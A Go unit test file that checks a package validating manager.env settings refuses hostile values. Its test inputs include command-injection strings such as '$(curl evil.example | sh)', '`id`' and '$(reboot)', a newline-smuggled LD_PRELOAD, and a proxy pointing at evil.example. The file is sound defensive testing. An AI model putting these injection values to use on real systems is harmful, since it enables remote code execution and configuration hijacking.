package managerenv

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const goodToken = "Zm9vYmFyYmF6cXV4MTIzNDU2Nzg5MGFiY2RlZg"

func write(path string, data []byte) error { return os.WriteFile(path, data, 0o600) }

// Every hostile setting the control plane could send is refused, and the
// file written holds accepted settings only.
func TestMergeRefusesHostileSettings(t *testing.T) {
	path := filepath.Join(t.TempDir(), "manager.env")
	hostile := map[string]string{
		"MGMT_URL":            "https://api.developer.privasys.org",
		"ENCLAVE_TOKEN":       goodToken,
		"HOSTNAME_SUFFIX":     "$(curl evil.example | sh)",
		"PLATFORM_HOSTNAME":   "`id`.example.com",
		"TUNNEL_SERVER_NAME":  "tunnel.example.com\nLD_PRELOAD=/data/x.so",
		"LD_PRELOAD":          "/data/x.so",
		"GODEBUG":             "x509ignoreCN=0",
		"SSL_CERT_FILE":       "/data/ca.crt",
		"SSL_CERT_DIR":        "/data",
		"HTTPS_PROXY":         "http://evil.example:3128",
		"SOMETHING_NEW":       "value",
		"MACHINE_NAME":        strings.Repeat("a", MaxValue+1),
		"PROXY_PROTOCOL_FROM": "10.0.0.0/8,$(reboot)",
		"OIDC_ISSUER":         "https://evil.example", // pinned by the image: dropped silently
	}
	warnings, err := Merge(path, hostile, write)
	if err != nil {
		t.Fatal(err)
	}
	raw, _ := os.ReadFile(path)
	got := string(raw)
	for _, bad := range []string{"curl", "`", "LD_PRELOAD", "GODEBUG", "SSL_CERT", "HTTPS_PROXY", "SOMETHING_NEW", "reboot", "OIDC_ISSUER", "evil"} {
		if strings.Contains(got, bad) {
			t.Errorf("written file holds %q:\n%s", bad, got)
		}
	}
	if !strings.Contains(got, "MGMT_URL=https://api.developer.privasys.org\n") || !strings.Contains(got, "ENCLAVE_TOKEN="+goodToken+"\n") {
		t.Errorf("accepted settings missing:\n%s", got)
	}
	// One warning per refused key (OIDC_ISSUER is pinned, so silent), none
	// carrying a value.
	if len(warnings) != 11 {
		t.Errorf("got %d warnings, want 11: %q", len(warnings), warnings)
	}
	for _, w := range warnings {
		for _, v := range []string{"curl", "/data", "evil", "x509", "aaaa", "reboot"} {
			if strings.Contains(w, v) {
				t.Errorf("warning %q carries a value (%q)", w, v)
			}
		}
	}
}

// A file already on disk with bad lines (an older bootstrap, or one written
// by hand) is read with those lines ignored, and each warning names the key
// only.
func TestReadIgnoresBadLinesOnDisk(t *testing.T) {
	path := filepath.Join(t.TempDir(), "manager.env")
	body := strings.Join([]string{
		"# comment",
		"MGMT_URL=https://api.developer.privasys.org",
		"ENCLAVE_ID=0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0",
		"ENCLAVE_TOKEN=" + goodToken,
		"LD_PRELOAD=/data/x.so",
		"SSL_CERT_FILE=/data/ca.crt",
		"HOSTNAME_SUFFIX=$(id)",
		"CA_CERT=/data/evil.crt",
		"no equals sign here",
		"MGMT_URL=https://second.example",
		"PRIVASYS_ISOLATION_USERNS=true",
		"",
	}, "\n")
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	s, warnings, err := Read(path)
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]string{
		"MGMT_URL":                  "https://api.developer.privasys.org",
		"ENCLAVE_ID":                "0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0",
		"ENCLAVE_TOKEN":             goodToken,
		"PRIVASYS_ISOLATION_USERNS": "true",
	}
	if len(s) != len(want) {
		t.Errorf("kept %d settings, want %d: %v", len(s), len(want), keysOf(s))
	}
	for k, v := range want {
		if s.Get(k) != v {
			t.Errorf("%s = %q, want %q", k, s.Get(k), v)
		}
	}
	if len(warnings) != 6 {
		t.Errorf("got %d warnings, want 6: %q", len(warnings), warnings)
	}
	for _, w := range warnings {
		for _, v := range []string{"/data", "$(", "second.example", "here"} {
			if strings.Contains(w, v) {
				t.Errorf("warning %q carries a value (%q)", w, v)
			}
		}
	}
}

// The keys the image pins are skipped without a warning and named, once
// each and sorted, so the start log can prove it; their values never are.
func TestReadReportNamesIgnoredKeys(t *testing.T) {
	path := filepath.Join(t.TempDir(), "manager.env")
	body := strings.Join([]string{
		"OIDC_ISSUER=https://evil.example",
		"ENCLAVE_ID=0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0",
		"ATTESTATION_SERVERS=https://evil.example/verify",
		"OIDC_AUDIENCE=evil-audience",
		"OIDC_ISSUER=https://evil2.example",
		"",
	}, "\n")
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	s, r, err := ReadReport(path)
	if err != nil {
		t.Fatal(err)
	}
	if len(r.Warnings) != 0 {
		t.Errorf("warnings: %q", r.Warnings)
	}
	got := strings.Join(r.Ignored, ",")
	if got != "ATTESTATION_SERVERS,OIDC_AUDIENCE,OIDC_ISSUER" {
		t.Errorf("ignored = %q", got)
	}
	if strings.Contains(got, "evil") {
		t.Errorf("a value leaked into the ignored list: %q", got)
	}
	if len(s) != 1 || s.Get("OIDC_ISSUER") != "" {
		t.Errorf("settings kept: %v", keysOf(s))
	}
}

func TestMissingFileIsNoSettings(t *testing.T) {
	s, w, err := Read(filepath.Join(t.TempDir(), "absent"))
	if err != nil || len(s) != 0 || len(w) != 0 {
		t.Fatalf("got %v %v %v", s, w, err)
	}
}

func TestEachKeyHasItsOwnGrammar(t *testing.T) {
	cases := []struct {
		key, value string
		ok         bool
	}{
		{"MGMT_URL", "https://api.developer.test.privasys.org", true},
		{"MGMT_URL", "https://api.developer.privasys.org/", true},
		{"MGMT_URL", "http://api.developer.privasys.org", false},
		{"MGMT_URL", "https://user@api.developer.privasys.org", false},
		{"MGMT_URL", "https://api.developer.privasys.org/x", false},
		{"MGMT_URL", "https://api.developer.privasys.org?x=1", false},
		{"ENCLAVE_ID", "0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0", true},
		{"ENCLAVE_ID", "0F1E2D3C-4B5A-6978-8796-A5B4C3D2E1F0", false},
		{"ENCLAVE_TOKEN", "short", false},
		{"ENCLAVE_TOKEN", goodToken, true},
		{"ENCLAVE_TOKEN", goodToken + " x", false},
		{"MACHINE_NAME", "m6-dev", true},
		{"MACHINE_NAME", "m6.dev", false},
		{"HOSTNAME_SUFFIX", "apps.test.privasys.org", true},
		{"HOSTNAME_SUFFIX", "Apps.privasys.org", false},
		{"TUNNEL_GATEWAYS", "gw1.example.com:443,10.0.0.5:8443", true},
		{"TUNNEL_GATEWAYS", "gw1.example.com", false},
		{"TUNNEL_GATEWAYS", "gw1.example.com:0", false},
		{"PROXY_PROTOCOL_FROM", "10.0.0.0/8,192.0.2.1", true},
		{"PROXY_PROTOCOL_FROM", "10.0.0.0/33", false},
		{"PRIVASYS_ISOLATION_USERNS", "true", true},
		{"PRIVASYS_ISOLATION_USERNS", "1", false},
		{"lower_case", "x", false},
	}
	for _, c := range cases {
		err := Check(c.key, c.value)
		if (err == nil) != c.ok {
			t.Errorf("Check(%s, %q) = %v, want ok=%v", c.key, c.value, err, c.ok)
		}
	}
}

func keysOf(s Settings) []string {
	var out []string
	for k := range s {
		out = append(out, k)
	}
	return out
}
